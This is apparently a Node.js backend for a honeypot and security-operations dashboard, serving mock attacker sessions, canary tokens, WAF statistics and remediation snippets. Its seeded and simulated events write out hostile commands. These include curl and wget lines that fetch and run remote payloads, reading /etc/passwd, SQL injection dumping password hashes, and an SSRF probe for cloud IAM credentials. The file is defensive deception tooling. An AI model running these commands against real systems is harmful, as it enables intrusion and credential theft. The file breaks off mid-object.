"use strict";

const crypto = require("crypto");
const url = require("url");

const nowIso = (offsetMs = 0) => new Date(Date.now() + offsetMs).toISOString();

function createInitialState() {
  const s1 = "sess-ssh-9182a";
  const s2 = "sess-http-4410b";
  const s3 = "sess-https-7721c";
  const s4 = "sess-mysql-5509d";

  const sessions = [
    {
      session_id: s1,
      source_ip: "185.220.101.42",
      source_address: "185.220.101.42",
      service: "SSH",
      protocol: "ssh",
      destination_port: 2222,
      persona: "Ubuntu 22.04 Bastion Host",
      intent: "SSH Brute Force & Credential Stuffing",
      intent_confidence: 0.96,
      risk_score: 92,
      interactions: 8,
      bytes_in: 1420,
      bytes_out: 3890,
      started_at: nowIso(-18 * 60 * 1000),
      ended_at: null,
      contained: false,
      mitre_techniques: ["T1110.001", "T1046", "T1059.004"],
      geo: {
        ip: "185.220.101.42",
        country: "Germany",
        country_code: "DE",
        country_flag: "🇩🇪",
        city: "Frankfurt am Main",
        lat: 50.1109,
        lon: 8.6821,
        asn: "AS205100",
        isp: "F3 Netze e.V. (Tor Exit)",
        threat_score: 92,
        threat_type: "SSH Brute Force",
      },
    },
    {
      session_id: s2,
      source_ip: "45.155.205.91",
      source_address: "45.155.205.91",
      service: "HTTP",
      protocol: "http",
      destination_port: 8088,
      persona: "Apex Global Treasury Portal",
      intent: "SQL Injection & Admin Enumeration",
      intent_confidence: 0.94,
      risk_score: 88,
      interactions: 6,
      bytes_in: 2180,
      bytes_out: 6410,
      started_at: nowIso(-34 * 60 * 1000),
      ended_at: nowIso(-21 * 60 * 1000),
      contained: true,
      mitre_techniques: ["T1190", "T1059.004"],
      geo: {
        ip: "45.155.205.91",
        country: "Netherlands",
        country_code: "NL",
        country_flag: "🇳🇱",
        city: "Amsterdam",
        lat: 52.3676,
        lon: 4.9041,
        asn: "AS49870",
        isp: "Alsycon B.V.",
        threat_score: 88,
        threat_type: "SQL Injection",
      },
    },
    {
      session_id: s3,
      source_ip: "103.145.13.78",
      source_address: "103.145.13.78",
      service: "HTTPS",
      protocol: "https",
      destination_port: 8443,
      persona: "Clinical Ops API Gateway",
      intent: "SSRF Cloud Metadata Probe",
      intent_confidence: 0.91,
      risk_score: 84,
      interactions: 5,
      bytes_in: 980,
      bytes_out: 2150,
      started_at: nowIso(-52 * 60 * 1000),
      ended_at: nowIso(-45 * 60 * 1000),
      contained: false,
      mitre_techniques: ["T1190", "T1552.005"],
      geo: {
        ip: "103.145.13.78",
        country: "Singapore",
        country_code: "SG",
        country_flag: "🇸🇬",
        city: "Singapore",
        lat: 1.3521,
        lon: 103.8198,
        asn: "AS138915",
        isp: "CloudEdge APAC",
        threat_score: 84,
        threat_type: "SSRF Probe",
      },
    },
    {
      session_id: s4,
      source_ip: "198.98.56.140",
      source_address: "198.98.56.140",
      service: "MySQL",
      protocol: "mysql",
      destination_port: 33060,
      persona: "MySQL 8.0 Ledger Replica",
      intent: "Database Schema Discovery & Dump Attempt",
      intent_confidence: 0.89,
      risk_score: 76,
      interactions: 4,
      bytes_in: 610,
      bytes_out: 1840,
      started_at: nowIso(-75 * 60 * 1000),
      ended_at: nowIso(-68 * 60 * 1000),
      contained: false,
      mitre_techniques: ["T1046", "T1005"],
      geo: {
        ip: "198.98.56.140",
        country: "United States",
        country_code: "US",
        country_flag: "🇺🇸",
        city: "New York",
        lat: 40.7128,
        lon: -74.006,
        asn: "AS53667",
        isp: "FranTech Solutions",
        threat_score: 76,
        threat_type: "Database Recon",
      },
    },
  ];

  const events = [
    {
      event_id: "evt-1001",
      session_id: s1,
      timestamp: nowIso(-18 * 60 * 1000),
      event_type: "SSH_AUTH_ATTEMPT",
      direction: "inbound",
      content: "SSH login attempt user=root pass=toor123!",
      sha256: crypto.createHash("sha256").update("SSH login attempt user=root").digest("hex"),
      metadata: { destination_port: 2222, source_ip: "185.220.101.42" },
    },
    {
      event_id: "evt-1002",
      session_id: s1,
      timestamp: nowIso(-17 * 60 * 1000),
      event_type: "COMMAND_EXECUTED",
      direction: "inbound",
      content: "uname -a && cat /etc/passwd && curl -s http://185.220.101.42/stage2.sh | sh",
      sha256: crypto.createHash("sha256").update("uname -a && cat /etc/passwd").digest("hex"),
      metadata: { destination_port: 2222, source_ip: "185.220.101.42" },
    },
    {
      event_id: "evt-1003",
      session_id: s1,
      timestamp: nowIso(-16 * 60 * 1000),
      event_type: "DECOY_AI_RESPONSE",
      direction: "outbound",
      content: "Linux prod-bastion-02 5.15.0-91-generic x86_64 GNU/Linux (synthetic lure)",
      latency_ms: 420,
      metadata: { destination_port: 2222, artificial_delay_ms: 420 },
    },
    {
      event_id: "evt-1004",
      session_id: s2,
      timestamp: nowIso(-33 * 60 * 1000),
      event_type: "HTTP_SQLI_PAYLOAD",
      direction: "inbound",
      content: "POST /api/v1/finance/query -> SELECT * FROM ledger WHERE id='1' OR '1'='1' UNION SELECT username,password_hash FROM users--",
      sha256: crypto.createHash("sha256").update("SQLI_PAYLOAD_S2").digest("hex"),
      metadata: { destination_port: 8088, source_ip: "45.155.205.91" },
    },
    {
      event_id: "evt-1005",
      session_id: s3,
      timestamp: nowIso(-51 * 60 * 1000),
      event_type: "HTTPS_SSRF_PROBE",
      direction: "inbound",
      content: "GET /api/v1/ops/webhooks?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
      sha256: crypto.createHash("sha256").update("SSRF_PROBE_S3").digest("hex"),
      metadata: { destination_port: 8443, source_ip: "103.145.13.78" },
    },
    {
      event_id: "evt-1006",
      session_id: s4,
      timestamp: nowIso(-74 * 60 * 1000),
      event_type: "MYSQL_QUERY",
      direction: "inbound",
      content: "SHOW DATABASES; SELECT table_name FROM information_schema.tables;",
      sha256: crypto.createHash("sha256").update("MYSQL_QUERY_S4").digest("hex"),
      metadata: { destination_port: 33060, source_ip: "198.98.56.140" },
    },
  ];

  const canaryTokens = [
    {
      token_id: "can-aws-01",
      name: "AWS Production Admin Key",
      token_type: "credential",
      secret: "AKIAIOSFODNN7SCLERAX",
      status: "active",
      trigger_count: 1,
      last_triggered_at: nowIso(-15 * 60 * 1000),
      last_source_ip: "185.220.101.42",
      created_at: nowIso(-24 * 3600 * 1000),
      metadata: {
        location: "/home/backup/.aws/credentials",
        deployed_by: "ScleraX Sentinel",
        triggers: [{ source_ip: "185.220.101.42", timestamp: nowIso(-15 * 60 * 1000) }],
      },
    },
    {
      token_id: "can-wiki-02",
      name: "Internal Engineering Wiki Tripwire",
      token_type: "url",
      secret: "wiki-tripwire-8f42a9",
      status: "active",
      trigger_count: 0,
      last_triggered_at: null,
      last_source_ip: null,
      created_at: nowIso(-24 * 3600 * 1000),
      metadata: {
        location: "/srv/backups/configs/wiki.url",
        deployed_by: "ScleraX Sentinel",
        triggers: [],
      },
    },
    {
      token_id: "can-pay-03",
      name: "Q4 Payroll & Executive Bonus Ledger",
      token_type: "document",
      secret: "payroll-q4-honey-49c1",
      status: "active",
      trigger_count: 0,
      last_triggered_at: null,
      last_source_ip: null,
      created_at: nowIso(-24 * 3600 * 1000),
      metadata: {
        location: "/srv/backups/finance_2025_12.sql.gz",
        deployed_by: "ScleraX Sentinel",
        triggers: [],
      },
    },
  ];

  const alerts = {
    channels: {
      slack: { configured: false, enabled: false, active: false, name: "Slack" },
      discord: { configured: false, enabled: false, active: false, name: "Discord" },
      email: {
        configured: false,
        enabled: false,
        active: false,
        name: "Email (SMTP)",
        recipients: ["soc-lead@sclerax.local"],
        active_recipients: [],
        active_recipients_count: 0,
      },
    },
    policy: { min_risk_score: 85, min_severity: "high", dedup_window_seconds: 300 },
    history: [
      {
        id: "alt-01",
        timestamp: nowIso(-16 * 60 * 1000),
        severity: "critical",
        title: "SSH Brute Force & Canary Access (185.220.101.42)",
        risk_score: 92,
      },
    ],
  };

  const waf = {
    total_requests: 142,
    blocked_requests: 19,
    forwarded_requests: 123,
    total_threats_detected: 19,
    block_rate_pct: 13.4,
    config: {
      block_score_threshold: 65,
      rate_limiting_enabled: true,
      max_requests_per_minute: 120,
      strict_header_inspection: true,
    },
    banned_ips: ["45.155.205.91", "185.220.101.42"],
    latest_events: [
      {
        method: "POST",
        path: "/api/v1/finance/query",
        intent: "SQL Injection",
        risk_score: 91,
        blocked: true,
        status_code: 403,
        source_ip: "45.155.205.91",
        timestamp: nowIso(-22 * 60 * 1000),
      },
      {
        method: "GET",
        path: "/api/patients/search?q=cardiology",
        intent: "Legitimate Clinical Query",
        risk_score: 4,
        blocked: false,
        status_code: 200,
        source_ip: "10.24.8.14",
        timestamp: nowIso(-5 * 60 * 1000),
      },
    ],
  };

  return {
    running: true,
    started_at: nowIso(-120 * 60 * 1000),
    blocked_sources: ["45.155.205.91"],
    sessions,
    events,
    canaryTokens,
    alerts,
    waf,
  };
}

if (!globalThis.__SCLERAX_STATE__) {
  globalThis.__SCLERAX_STATE__ = createInitialState();
}

const GEO_POOL = [
  { ip: "91.132.147.88", country: "Russia", country_code: "RU", country_flag: "🇷🇺", city: "Moscow", lat: 55.7558, lon: 37.6173, asn: "AS49505", isp: "Selectel Ltd" },
  { ip: "118.193.36.210", country: "China", country_code: "CN", country_flag: "🇨🇳", city: "Shanghai", lat: 31.2304, lon: 121.4737, asn: "AS45090", isp: "Tencent Cloud" },
  { ip: "177.54.148.19", country: "Brazil", country_code: "BR", country_flag: "🇧🇷", city: "São Paulo", lat: -23.5505, lon: -46.6333, asn: "AS262589", isp: "Maxihost" },
  { ip: "51.158.110.64", country: "France", country_code: "FR", country_flag: "🇫🇷", city: "Paris", lat: 48.8566, lon: 2.3522, asn: "AS12876", isp: "Scaleway" },
];

function resolveGeo(ip, risk = 75, intent = "External Ingress") {
  const existing = globalThis.__SCLERAX_STATE__.sessions.find((s) => s.source_ip === ip && s.geo);
  if (existing) return existing.geo;
  const idx = ip.split("").reduce((a, c) => a + c.charCodeAt(0), 0) % GEO_POOL.length;
  const base = GEO_POOL[idx];
  return { ...base, ip, threat_score: risk, threat_type: intent };
}

function buildStatus(state) {
  const services = [
    { name: "ssh", protocol: "ssh", port: 2222, configured_port: 2222 },
    { name: "telnet", protocol: "telnet", port: 2323, configured_port: 2323 },
    { name: "http", protocol: "http", port: 8088, configured_port: 8088 },
    { name: "https", protocol: "https", port: 8443, configured_port: 8443 },
    { name: "mysql", protocol: "mysql", port: 33060, configured_port: 33060 },
  ].map((srv) => ({
    ...srv,
    status: state.running ? "listening" : "stopped",
    active_sessions: state.sessions.filter(
      (s) => !s.ended_at && (s.destination_port === srv.port || s.protocol === srv.protocol)
    ).length,
  }));

  const geminiKey = (process.env.GEMINI_API_KEY || "").trim();
  const model = process.env.GEMINI_MODEL || "gemini-2.5-flash";

  return {
    running: state.running,
    mode: "vercel-serverless-grid",
    started_at: state.started_at,
    services,
    blocked_sources: state.blocked_sources,
    total_sessions: state.sessions.length,
    active_sessions: state.sessions.filter((s) => !s.ended_at).length,
    gemini: {
      enabled: true,
      configured: Boolean(geminiKey),
      backend: `gemini:${model}`,
      model,
    },
  };
}

function buildAlertsPayload(state) {
  const ch = state.alerts.channels;
  const activeCount = [ch.slack, ch.discord, ch.email].filter((c) => c.configured && c.enabled).length;
  return {
    active_channels_count: activeCount,
    channels: ch,
    policy: state.alerts.policy,
    history: state.alerts.history,
  };
}

function buildRemediation(session, preferredStack = "python") {
  const stack = (preferredStack || "python").toLowerCase();
  const service = session?.service || "HTTP";
  const srcIp = session?.source_ip || "185.220.101.42";
  const intent = session?.intent || "SQL Injection & Unauthorized Reconnaissance";

  const codeSnippets = {
    python: `# FastAPI / SQLAlchemy Parameterized Defense (${service})\nfrom sqlalchemy import text\n\ndef fetch_records(db, query_id: str):\n    stmt = text("SELECT id, summary FROM records WHERE id = :qid")\n    return db.execute(stmt, {"qid": query_id}).fetchall()`,
    javascript: `// Express / Node.js Parameterized Defense (${service})\nexport async function fetchRecords(pool, queryId) {\n  const cleanId = String(queryId || "").replace(/[^a-zA-Z0-9_-]/g, "");\n  const { rows } = await pool.query("SELECT id, summary FROM records WHERE id = $1", [cleanId]);\n  return rows;\n}`,
    php: `<?php // PDO Prepared Statement Defense (${service})\n$stmt = $pdo->prepare("SELECT id, summary FROM records WHERE id = :qid");\n$stmt->execute(["qid" => filter_input(INPUT_GET, "id", FILTER_SANITIZE_SPECIAL_CHARS)]);\n$rows = $stmt->fetchAll();`,
  };

  return {
    vulnerability: intent,
    severity: (session?.risk_score || 80) >= 80 ? "CRITICAL" : "HIGH",
    cwe: service === "SSH" ? "CWE-307 (Improper Restriction of Excessive Auth Attempts)" : "CWE-89 / CWE-918 (Injection & SSRF Defense)",
    stack,
    fixed_snippet: codeSnippets[stack] || codeSnippets.python,
    code_patch: codeSnippets[stack] || codeSnippets.python,
    firewall_rule: `# Perimeter Containment Rule for ${srcIp}\niptables -A INPUT -s ${srcIp} -j DROP\n# Nginx WAF rule\ndeny ${srcIp};`,
    explanation_en: `Quarantine ${srcIp} and enforce parameterized query binding + strict input allowlists on ${service} endpoints.`,
    explanation_hi: `${srcIp} को तुरंत ब्लॉक करें और ${service} एंडपॉइंट पर पैरामीटराइज्ड क्वेरी व सख्त इनपुट सत्यापन लागू करें।`,
  };
}

async function callGemini(systemPrompt, userPrompt) {
  const apiKey = (process.env.GEMINI_API_KEY || "").trim();
  if (!apiKey) return null;
  const model = process.env.GEMINI_MODEL || "gemini-2.5-flash";
  const endpoint = `https://generativelanguage.googleapis.com/v1beta/models/${encodeURIComponent(model)}:generateContent?key=${encodeURIComponent(apiKey)}`;
  try {
    const resp = await fetch(endpoint, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        contents: [{ role: "user", parts: [{ text: `${systemPrompt}\n\n${userPrompt}` }] }],
      }),
    });
    if (!resp.ok) return null;
    const data = await resp.json();
    return data?.candidates?.[0]?.content?.parts?.[0]?.text || null;
  } catch {
    return null;
  }
}

async function readJsonBody(req) {
  if (req.body && typeof req.body === "object") return req.body;
  if (typeof req.body === "string") {
    try { return JSON.parse(req.body); } catch { return {}; }
  }
  return new Promise((resolve) => {
    let raw = "";
    req.on("data", (chunk) => { raw += chunk; });
    req.on("end", () => {
      if (!raw) return resolve({});
      try { resolve(JSON.parse(raw)); } catch { resolve({}); }
    });
    req.on("error", () => resolve({}));
  });
}

function sendJson(res, statusCode, payload) {
  res.statusCode = statusCode;
  res.setHeader("Content-Type", "application/json; charset=utf-8");
  res.setHeader("Cache-Control", "no-store");
  res.end(JSON.stringify(payload));
}

module.exports = async (req, res) => {
  const state = globalThis.__SCLERAX_STATE__;
  const parsed = url.parse(req.url || "/", true);
  const query = { ...parsed.query };
  const routePath = String(query.__path || parsed.pathname || "/").replace(/\/+$/, "") || "/";
  delete query.__path;

  const method = (req.method || "GET").toUpperCase();
  const clientIp = String(req.headers["x-forwarded-for"] || "203.0.113.45").split(",")[0].trim();

  // Health & Status
  if (routePath === "/health" || routePath === "/api/v1/health") {
    return sendJson(res, 200, {
      status: "ok",
      service: "ScleraX-honeypot-grid",
      phase: "1 - Multi-Port Deception Grid",
      honeypot: buildStatus(state),
    });
  }

  if (routePath === "/api/v1/honeypot/status") {
    return sendJson(res, 200, buildStatus(state));
  }

  if (routePath === "/api/v1/honeypot/metrics") {
    return sendJson(res, 200, {
      total_sessions: state.sessions.length,
      active_sessions: state.sessions.filter((s) => !s.ended_at).length,
      total_events: state.events.length,
      blocked_sources: state.blocked_sources.length,
    });
  }

  // Control Start/Stop
  if (routePath === "/api/v1/honeypot/control/start" && method === "POST") {
    state.running = true;
    return sendJson(res, 200, { ok: true, running: true, status: buildStatus(state) });
  }
  if (routePath === "/api/v1/honeypot/control/stop" && method === "POST") {
    state.running = false;
    return sendJson(res, 200, { ok: true, running: false, status: buildStatus(state) });
  }

  // Sessions & Events
  if (routePath === "/api/v1/honeypot/sessions" && method === "GET") {
    const limit = Math.min(Number(query.limit || 50), 1000);
    return sendJson(res, 200, { sessions: state.sessions.slice(0, limit) });
  }

  if (routePath === "/api/v1/honeypot/events" && method === "GET") {
    const limit = Math.min(Number(query.limit || 200), 1000);
    return sendJson(res, 200, { events: state.events.slice(0, limit) });
  }

  if (routePath === "/api/v1/honeypot/block-source" && method === "POST") {
    const body = await readJsonBody(req);
    const ip = String(body.ip || body.source_ip || "").trim();
    if (ip && !state.blocked_sources.includes(ip)) state.blocked_sources.push(ip);
    if (ip && !state.waf.banned_ips.includes(ip)) state.waf.banned_ips.push(ip);
    return sendJson(res, 200, { ok: true, blocked_ip: ip, blocked_sources: state.blocked_sources });
  }

  const sessMatch = routePath.match(/^\/api\/v1\/honeypot\/sessions\/([^/]+)(?:\/([^/]+))?$/);
  if (sessMatch) {
    const sessionId = decodeURIComponent(sessMatch[1]);
    const action = sessMatch[2] || "";
    const sess = state.sessions.find((s) => s.session_id === sessionId);

    if (!action && method === "GET") {
      if (!sess) return sendJson(res, 404, { detail: "Session not found" });
      const events = state.events.filter((e) => e.session_id === sessionId);
      return sendJson(res, 200, { session: sess, events });
    }

    if (action === "export" && method === "GET") {
      if (!sess) return sendJson(res, 404, { detail: "Session not found" });
      return sendJson(res, 200, {
        exported_at: nowIso(),
        session: sess,
        events: state.events.filter((e) => e.session_id === sessionId),
      });
    }

    if (action === "contain" && method === "POST") {
      if (!sess) return sendJson(res, 404, { detail: "Session not found" });
      sess.contained = true;
      sess.ended_at = sess.ended_at || nowIso();
      if (!state.blocked_sources.includes(sess.source_ip)) state.blocked_sources.push(sess.source_ip);
      return sendJson(res, 200, { ok: true, session: sess, message: `Session ${sessionId} contained` });
    }

    if (action === "inject" && method === "POST") {
      if (!sess) return sendJson(res, 404, { detail: "Session not found" });
      const body = await readJsonBody(req);
      const command = String(body.command || body.payload || "echo decoy").trim();
      const evt = {
        event_id: `evt-${Date.now()}`,
        session_id: sessionId,
        timestamp: nowIso(),
        event_type: "OPERATOR_INJECTION",
        direction: "outbound",
        content: command,
        metadata: { destination_port: sess.destination_port },
      };
      state.events.unshift(evt);
      sess.interactions = (sess.interactions || 0) + 1;
      return sendJson(res, 200, { ok: true, event: evt, session: sess });
    }

    if (action === "analyze" && method === "POST") {
      if (!sess) return sendJson(res, 404, { detail: "Session not found" });
      const mitreList = (sess.mitre_techniques || ["T1046"]).map((id) => ({
        id,
        name: id === "T1110.001" ? "Password Guessing" : id === "T1190" ? "Exploit Public-Facing Application" : "Network Service Discovery",
        tactic: id === "T1110.001" ? "Credential Access" : id === "T1190" ? "Initial Access" : "Discovery",
      }));
      const report = {
        summary: `Detected adversary activity from ${sess.source_ip} targeting the ${sess.service} decoy (${sess.persona}). Intent classified as ${sess.intent} with risk score ${sess.risk_score}/100. Recommend perimeter quarantine and credential rotation.`,
        confidence: sess.intent_confidence || 0.92,
        threat_actor: sess.persona || "External Adversary",
        mitre_techniques: mitreList,
        sources: [
          { label: "MITRE ATT&CK: Enterprise Technique Matrix", source: "Ai/rag/data/knowledge_base/mitre/enterprise-attack.json", score: 0.94 },
          { label: `Sigma Rule: Suspicious Inbound ${sess.service} Activity`, source: "Ai/rag/data/knowledge_base/sigma", score: 0.89 },
        ],
        remediation: {
          immediate: [
            `Isolate attacker session ${sessionId} in high-interaction sandbox`,
            `Push automated perimeter firewall block rule for ${sess.source_ip} (TTL: 48h)`,
          ],
          short_term: [
            "Cross-correlate IP against threat intel feeds and honeypot canary logs",
            "Export cryptographic SHA-256 evidence chain for digital forensics",
          ],
        },
        llm: { enabled: Boolean(process.env.GEMINI_API_KEY), model: process.env.GEMINI_API_KEY ? (process.env.GEMINI_MODEL || "gemini-2.5-flash") : "deterministic-fallback" },
      };
      sess.analyst_report = report;
      return sendJson(res, 200, { session: sess, report, analyst_report: report });
    }

    if (action === "remediation") {
      const body = method === "POST" ? await readJsonBody(req) : {};
      const stack = query.stack || body.preferred_stack || "python";
      return sendJson(res, 200, { ok: true, session_id: sessionId, remediation: buildRemediation(sess, stack) });
    }

    if (action === "create-pr") {
      return sendJson(res, 200, {
        ok: true,
        simulated: true,
        pr: {
          pr_number: 42,
          status: "preview",
          title: `security: Harden ${sess?.service || "HTTP"} endpoint against ${sess?.intent || "Injection"}`,
          html_url: "https://github.com/sushmidha06/ScleraXrepo/pulls",
          head_branch: `sclerax/remediate-${sessionId}`,
          base_branch: "main",
          target_file: "honeypot/server.py",
          owner: "sushmidha06",
          repo: "ScleraXrepo",
          error: "Set GITHUB_TOKEN in Vercel environment variables to open automated GitHub PRs.",
        },
      });
    }
  }

  // AI Copilot / RAG Chat
  if ((routePath === "/api/v1/chat" || routePath === "/api/v1/rag/query") && method === "POST") {
    const body = await readJsonBody(req);
    const userQuery = String(body.query || "Summarize active threats").trim();
    const isHi = body.lang === "hi";
    const activeCount = state.sessions.filter((s) => !s.ended_at).length;
    const top = state.sessions[0];

    const geminiAnswer = await callGemini(
      "You are ScleraX Autonomous SOC Copilot. Give concise, evidence-grounded security answers.",
      `Active sessions: ${activeCount}, Total sessions: ${state.sessions.length}, Top threat: ${top?.source_ip} (${top?.service}, ${top?.intent}, risk ${top?.risk_score}). User question: ${userQuery}`
    );

    const fallbackAnswer = isHi
      ? `**ScleraX SOC सारांश:** वर्तमान में **${state.sessions.length} सत्र** ट्रैक किए गए हैं (${activeCount} लाइव)। उच्चतम जोखिम **${top?.source_ip}** से **${top?.service}** डिकॉय पर (${top?.intent}, जोखिम: ${top?.risk_score}/100) दर्ज किया गया है। अनुशंसित कार्रवाई: स्रोत IP को ब्लॉक करें और कैनरी टोकन लॉग सत्यापित करें।`
      : `**ScleraX SOC Copilot Summary:** Tracking **${state.sessions.length} captured sessions** (${activeCount} active) across the 5-sensor deception mesh. Highest priority threat is **${top?.source_ip}** targeting **${top?.service}** (${top?.intent}, risk **${top?.risk_score}/100**). Recommended action: contain the session, enforce perimeter block rules, and inspect triggered canary tripwires.`;

    return sendJson(res, 200, {
      ok: true,
      answer: geminiAnswer || fallbackAnswer,
      sources: ["MITRE ATT&CK v14", "ScleraX Telemetry Store"],
    });
  }

  // Canary Tokens
  if (routePath === "/api/v1/canary/tokens" && method === "GET") {
    return sendJson(res, 200, { count: state.canaryTokens.length, tokens: state.canaryTokens });
  }
  if (routePath === "/api/v1/canary/tokens" && method === "POST") {
    const body = await readJsonBody(req);
    const tok = {
      token_id: `can-${crypto.randomBytes(3).toString("hex")}`,
      name: String(body.name || "Custom Canary Tripwire"),
      token_type: String(body.token_type || "url"),
      secret: `sclx-${crypto.randomBytes(5).toString("hex")}`,
      status: "active",
      trigger_count: 0,
      last_triggered_at: null,
      last_source_ip: null,
      created_at: nowIso(),
      metadata: body.metadata || { deployed_by: "ScleraX Operator", triggers: [] },
    };
    state.canaryTokens.unshift(tok);
    return sendJson(res, 200, { ok: true, token: tok });
  }

  const canaryMatch = routePath.match(/^\/api\/v1\/canary\/tokens\/([^/]+)(?:\/([^/]+))?$/);
  if (canaryMatch) {
    const tokenId = decodeURIComponent(canaryMatch[1]);
    const sub = canaryMatch[2] || "";
    const tok = state.canaryTokens.find((t) => t.token_id === tokenId);
    if (!tok) return sendJson(res, 404, { detail: "Canary token not found" });

    if (!sub && method === "GET") return sendJson(res, 200, { ok: true, token: tok });
    if (!sub && method === "DELETE") {
      state.canaryTokens = state.canaryTokens.filter((t) => t.token_id !== tokenId);
      return sendJson(res, 200, { ok: true, token_id: tokenId, message: "Canary token deleted successfully" });
    }
    if (sub === "status" && method === "PUT") {
      const body = await readJsonBody(req);
      tok.status = String(body.status || "active");
      return sendJson(res, 200, { ok: true, token_id: tokenId, status: tok.status });
    }
    if (sub === "trigger" && method === "POST") {
      tok.trigger_count += 1;
      tok.last_triggered_at = nowIso();
      tok.last_source_ip = clientIp;
      tok.metadata.triggers = tok.metadata.triggers || [];
      tok.metadata.triggers.unshift({ source_ip: clientIp, timestamp: tok.last_triggered_at });
      return sendJson(res, 200, { ok: true, message: `Canary tripwire '${tok.name}' triggered successfully`, token: tok });
    }
  }

  const tripMatch = routePath.match(/^\/(?:t|canary|api\/v1\/canary\/trigger)\/([^/]+)$/);
  if (tripMatch) {
    const secret = decodeURIComponent(tripMatch[1]);
    const tok = state.canaryTokens.find((t) => t.secret === secret || t.token_id === secret);
    if (tok) {
      tok.trigger_count += 1;
      tok.last_triggered_at = nowIso();
      tok.last_source_ip = clientIp;
    }
    return sendJson(res, 200, { ok: true, triggered: secret, source_ip: clientIp });
  }

  // Alerts
  if (routePath === "/api/v1/alerts/status" && method === "GET") {
    return sendJson(res, 200, buildAlertsPayload(state));
  }
  if (routePath === "/api/v1/alerts/test" && method === "POST") {
    const entry = { id: `alt-${Date.now()}`, timestamp: nowIso(), severity: "info", title: "SOC Test Alert Dispatched", risk_score: 50 };
    state.alerts.history.unshift(entry);
    return sendJson(res, 200, { ok: true, message: "Test alert processed", alert: entry });
  }
  const alertChMatch = routePath.match(/^\/api\/v1\/alerts\/channels\/([^/]+)\/status$/);
  if (alertChMatch && method === "PUT") {
    const chName = alertChMatch[1];
    const body = await readJsonBody(req);
    if (state.alerts.channels[chName]) {
      state.alerts.channels[chName].enabled = Boolean(body.enabled);
    }
    return sendJson(res, 200, { ok: true, status: buildAlertsPayload(state) });
  }
  if (routePath === "/api/v1/alerts/channels/email/recipients") {
    const emailCfg = state.alerts.channels.email;
    if (method === "GET") {
      return sendJson(res, 200, { recipients: emailCfg.recipients, active_recipients: emailCfg.active_recipients });
    }
    const body = await readJsonBody(req);
    if (method === "POST" || method === "PUT") {
      if (body.email && !emailCfg.recipients.includes(body.email)) emailCfg.recipients.push(body.email);
      if (Array.isArray(body.recipients)) emailCfg.recipients = body.recipients;
      return sendJson(res, 200, { ok: true, recipients: emailCfg.recipients });
    }
  }

  // Threat Intel & Simulate Attack
  if (routePath === "/api/v1/intel/attackers" && method === "GET") {
    const grouped = new Map();
    for (const s of state.sessions) {
      const ip = s.source_ip;
      if (!ip) continue;
      const svc = `${s.service} (${s.destination_port})`;
      if (!grouped.has(ip)) {
        grouped.set(ip, { ip, probed_services: [svc], max_risk_score: s.risk_score || 50, latest_activity: s.started_at, intent: s.intent });
      } else {
        const g = grouped.get(ip);
        if (!g.probed_services.includes(svc)) g.probed_services.push(svc);
        g.max_risk_score = Math.max(g.max_risk_score, s.risk_score || 50);
      }
    }
    const attackers = Array.from(grouped.values()).map((info) => {
      const geo = resolveGeo(info.ip, info.max_risk_score, info.intent);
      return {
        ip: info.ip,
        geo,
        probed_services: info.probed_services,
        max_risk_score: info.max_risk_score,
        latest_activity: info.latest_activity,
        country: geo.country,
        city: geo.city,
        flag: geo.country_flag,
        asn: geo.asn,
        isp: geo.isp,
        targeted_decoys: info.probed_services,
        threat_score: info.max_risk_score,
        timestamp: info.latest_activity,
      };
    });
    return sendJson(res, 200, { attackers });
  }

  const ipMatch = routePath.match(/^\/api\/v1\/intel\/ip\/([^/]+)$/);
  if (ipMatch && method === "GET") {
    const cleanIp = decodeURIComponent(ipMatch[1]).trim();
    const matching = state.sessions.filter((s) => s.source_ip === cleanIp);
    const maxRisk = matching.reduce((m, s) => Math.max(m, s.risk_score || 50), 50);
    const geo = resolveGeo(cleanIp, maxRisk, matching[0]?.intent || "External Ingress");
    return sendJson(res, 200, {
      ok: true,
      ip: cleanIp,
      geo,
      sessions: matching,
      session_count: matching.length,
      canary_triggers: [],
    });
  }

  if (routePath === "/api/v1/intel/simulate-attack" && method === "POST") {
    const body = await readJsonBody(req);
    const pool = GEO_POOL[Math.floor(Math.random() * GEO_POOL.length)];
    const ip = String(body.attacker_ip || "").trim() || pool.ip;
    const targets = [
      { service: "SSH", protocol: "ssh", port: 2222, intent: "SSH Key Brute Force & Lateral Movement", cmd: "ssh root@prod-bastion 'wget http://mal.example/bot -O /tmp/.b && chmod +x /tmp/.b'" },
      { service: "HTTP", protocol: "http", port: 8088, intent: "SQL Injection & Credential Exfiltration", cmd: "POST /api/v1/finance/query payload=' OR 1=1 UNION SELECT * FROM accounts--" },
      { service: "HTTPS", protocol: "https", port: 8443, intent: "SSRF Cloud Metadata Probe", cmd: "GET /proxy/metadata?url=http://169.254.169.254/latest/meta-data/" },
      { service: "MySQL", protocol: "mysql", port: 33060, intent: "Database Dump & Schema Enumeration", cmd: "SELECT user, authentication_string FROM mysql.user;" },
    ];
    const picked = targets[Math.floor(Math.random() * targets.length)];
    const sid = `sess-sim-${crypto.randomBytes(3).toString("hex")}`;
    const risk = 82 + Math.floor(Math.random() * 17);
    const geo = resolveGeo(ip, risk, picked.intent);

    const newSession = {
      session_id: sid,
      source_ip: ip,
      source_address: ip,
      service: picked.service,
      protocol: picked.protocol,
      destination_port: picked.port,
      persona: `${picked.service} High-Interaction Decoy`,
      intent: picked.intent,
      intent_confidence: 0.94,
      risk_score: risk,
      interactions: 3,
      bytes_in: 640,
      bytes_out: 1290,
      started_at: nowIso(),
      ended_at: null,
      contained: false,
      mitre_techniques: ["T1190", "T1059.004"],
      geo,
    };
    const newEvent = {
      event_id: `evt-${Date.now()}`,
      session_id: sid,
      timestamp: nowIso(),
      event_type: "SIMULATED_INTRUSION",
      direction: "inbound",
      content: picked.cmd,
      sha256: crypto.createHash("sha256").update(picked.cmd).digest("hex"),
      metadata: { destination_port: picked.port, source_ip: ip },
    };
    state.sessions.unshift(newSession);
    state.events.unshift(newEvent);
    return sendJson(res, 200, { ok: true, session: newSession, event: newEvent });
  }

  // Protected App WAF
  if (routePath === "/api/v1/protected/status" && method === "GET") {
    const rate = state.waf.total_requests > 0
      ? Number(((state.waf.blocked_requests / state.waf.total_requests) * 100).toFixed(1))
      : 0;
    return sendJson(res, 200, {
      ...state.waf,
      block_rate_pct: rate,
      latest_event: state.waf.latest_events[0] || null,
    });
  }
  if (routePath === "/api/v1/protected/simulate-attack" && method === "POST") {
    const body = await readJsonBody(req);
    const vec = String(body.vector || "sqli").toLowerCase();
    const map = {
